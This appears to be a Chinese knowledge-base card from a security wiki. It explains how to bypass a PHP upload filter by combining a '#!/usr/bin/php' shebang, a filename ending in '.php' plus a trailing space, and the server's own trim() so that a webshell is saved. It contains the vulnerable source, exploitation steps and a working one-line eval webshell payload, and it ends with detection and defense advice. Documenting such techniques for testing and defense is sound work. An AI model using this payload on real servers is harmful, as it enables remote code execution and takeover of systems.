---
id: web-generic-file-upload-php-shebang-mime-content-type-extension-trailing-space-trim
title: PHP 上传三重校验绕过：`#!/usr/bin/php` shebang 让 fileinfo/mime_content_type 判为 text/x-php（过「必须是 PHP」门且不以 `<?` 开头），文件名 `.php` 后加空格/TAB 使精确后缀比较失配、保存时 trim 还原 `.php`
type: scenario
domain: web
path: web/generic/file-upload
technique: php-upload-shebang-mime-content-type-extension-trailing-space-trim
tags:
- web
- php
- file-upload
- mime-check
- fileinfo
- shebang
- extension-bypass
- trailing-space
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:21:03+08:00'
  notes: 已对照原文 upload.php 源码核对；mime_content_type 按 shebang 认作 text/x-php、checkContent 只拒 <? 开头、checkExts 末段精确比较被尾空格/TAB 绕过、upload() 的 trim 还原 .php 及 rand_name(64) 均与原文一致。
url: /docs/web/generic/file-upload/web-generic-file-upload-php-shebang-mime-content-type-extension-trailing-space-trim/
draft: false
kb_aliases:
- mime_content_type shebang 绕过
- fileinfo PHP 脚本识别
- '#!/usr/bin/php 绕过上传'
- 上传内容 <? 开头检查绕过
- 后缀尾空格 trim 还原 php
---

# 一句话结论

当 PHP 上传接口用 `mime_content_type()`（fileinfo/libmagic）要求文件「是 PHP」（返回 `text/php` 或 `text/x-php`），又用「内容是否以 `<?` 开头」和「最后一个点后的扩展名精确比较」做黑名单时，可用三段组合同时绕过：文件头加一行 `#!/usr/bin/php`（libmagic 按 shebang 把文件认作 PHP 脚本，且内容不再以 `<?` 开头）、文件名写成 `x.php `（`.php` 后追加空格或 TAB，使 `strtolower(end(explode('.', name)))` 得 `php ` 不中黑名单）、保存时应用自己 `trim(end(...))` 又把后缀还原成 `.php`——最终落盘为随机名 `.php` webshell。

# 原理

- **MIME 门由 fileinfo 按内容判定**：`checkMIME` 用 `mime_content_type($file['tmp_name'])`，只接受 `text/php`、`text/x-php`。libmagic 既能从 `<?php` 也**能从 shebang `#!/usr/bin/php`** 识别出 PHP 脚本——所以文件首行写 shebang 时 MIME 仍是 `text/x-php`，过门。
- **内容首字符检查**：`checkContent` 为 `if (stripos($content, '<?') === 0) return false;`，只拒绝**以 `<?` 开头**的内容。shebang 让内容以 `#!` 开头，检查通过；后续照常写 `<?php ... ?>`，Apache mod_php 会把 shebang 行当普通文本输出、再执行真正的 PHP 代码。
- **扩展名精确比较的黑名单**：`checkExts` 取 `strtolower($filename[count($filename)-1])`（`explode('.') ` 最后一段）与 `['php','php3','php4','php5','pht','phtml','inc']` 做 `in_array` 精确匹配，命中返回 false（拒绝）。文件名写成 `x.php `（`.php` 后加一个空格，或 TAB）时最后一段是 `php `/`php\t`，不在数组中 → 通过。
- **保存时 trim 把后缀还原**：`upload()` 里 `$newname = rand_name() . "." . trim(end(explode('.', $file['name'])));`——`trim` 去掉尾随空白，后缀回到 `php`，最终落盘为 `<random>.php`（随机名 rand_name(64) 生成 64 位随机串，字符池 63 个字符，不可预测）。
- **为什么「校验通过」与「必须是 PHP」不矛盾**：MIME 判 PHP 与「不以 `<?` 开头」由同一份内容同时满足，靠的是 libmagic 对 shebang 的解释与 `stripos(...,'<?')===0` 只看位置 0 的写法差异；扩展名读写用的是同一名字的两种裁剪方式（校验不 trim、保存 trim）。
- **边界**：`stripos($content,'<?')===0` 只查位置 0，不是全文搜索；若代码改成 `strpos($content,'<?') !== false` 或正则全文查 `<?`，shebang 方案失效。扩展名绕过依赖保存时 `trim`；若保存用未 trim 的原始段，落盘会是 `.php ` 这类容器不解析的名字。最终文件名随机，需要另外的途径（注入/列目录/回显）获得名字才能访问 webshell。

# 触发条件

- PHP 上传接口用 `mime_content_type()` 要求 `text/php`/`text/x-php`（或类似的「必须检测为 PHP」约束）。
- 内容检查是「是否以 `<?` 开头」而非全文匹配。
- 后缀校验对 `explode('.')` 末段做精确比较（黑名单/白名单均可能），且保存命名时对末段做 `trim`。
- 上传目录可被 Web 访问并解析 `.php`。
- 落盘文件名随机时，攻击者需要能获得文件名（注入、目录遍历、前端回显等）才能访问。

# 利用步骤

1. 构造内容：首行 `#!/usr/bin/php`，换行后写 `<?php ... ?>`（一句话/webshell）。
2. 构造文件名：`x.php` 后追加空格或 TAB（`x.php ` / `x.php\t`），multipart 的 filename 原样带上。
3. 上传：MIME 得 `text/x-php`（shebang）、内容不以 `<?` 开头、末段 `php ` 不中黑名单 → 三者全过。
4. 服务端 `trim` 后落盘为随机名 `.php`；获得随机文件名后访问即执行。

# PoC

```text
# 文件内容（注意首行 shebang，PHP 代码另起一行）
#!/usr/bin/php
<?php @eval($_POST['x']); ?>

# multipart 上传的文件名（.php 后带一个空格，或换成 TAB）
filename="x.php "
```

```php
// 被绕过的校验逻辑（原文源码）
function checkMIME($file) {
    $php_ext = array("text/php", "text/x-php");           // mime_content_type 返回值
    $type = mime_content_type($file['tmp_name']);
    if(!in_array(strtolower($type), $php_ext)){ die("i need php file"); }
}
function checkContent($content) {
    if (stripos($content, '<?') === 0) { return false; }   // 只拒绝以 <? 开头
    return true;
}
function checkExts($filename) {
    $AllowedExt = array('php','php3','php4','php5','pht','phtml','inc');
    $filename = explode('.', $filename);
    if (in_array(strtolower($filename[count($filename)-1]), $AllowedExt)) { return false; } // 未 trim
    return true;
}
// upload(): $newname = rand_name() . "." . trim(end(explode('.', $file['name'])));  // 保存时 trim 还原 .php
```

# 变体与关联

- 若 MIME 检查要求 `<?php` 开头的文件（如按 `text/x-php` 识别但另查首 5 字节），shebang 不可用，改用 GIF/PNG 等短头 + 合法 PHP MIME 组合视检查方式而定。
- 若扩展名校验做了 trim 或 `pathinfo`，改试尾点、`::$DATA`、双扩展名、大小写、`.php.` 等（见相关卡）。
- 若保存名未 trim，或文件名不可控（固定随机名且无回显），此路不完整。
- [[web-generic-file-upload-extension-blacklist-trailing-space]]：同样是「后缀精确比较失配 + 落盘去尾空格还原」，但该卡靠 Windows 文件系统去空格，本卡靠应用自己 `trim()`，且额外包含 `mime_content_type`/shebang 与 `<?` 开头检查的绕过。
- [[web-generic-file-upload-fckeditor-connector-trailing-space-php]]：FCKeditor 黑名单 + Windows 落盘尾空格变体。
- [[web-generic-file-upload-wordpress-wpdiscuz-wmuuploadfiles-mime-only-php]]：`mime_content_type` 只查 MIME 不查后缀的另一面（WPCdiscuz）。
- [[web-php-deserialization-finfo-file-buffer-mime-content-type-phar-trigger]]：fileinfo/`mime_content_type` 识别 phar 的另一类用法。

# 检测与防御

- 检测：上传文件内容首行为 `#!/usr/bin/php` 等 shebang；multipart filename 尾随空格/TAB；上传目录出现随机名 `.php`；WAF/日志中对 `filename=".*\.php\s+"` 告警。
- 防御：MIME 与后缀一致校验（`finfo` + 白名单后缀 + 重命名）；内容做全文 `<?`、`<?php`、短标签、`<%` 等检测而不是只看位置 0；校验与保存用同一份规范化文件名（先 `trim`/`basename` 再比较）；上传目录禁止脚本执行；文件名避免随机化到无法追踪、或改写为 `随机.非执行后缀`。
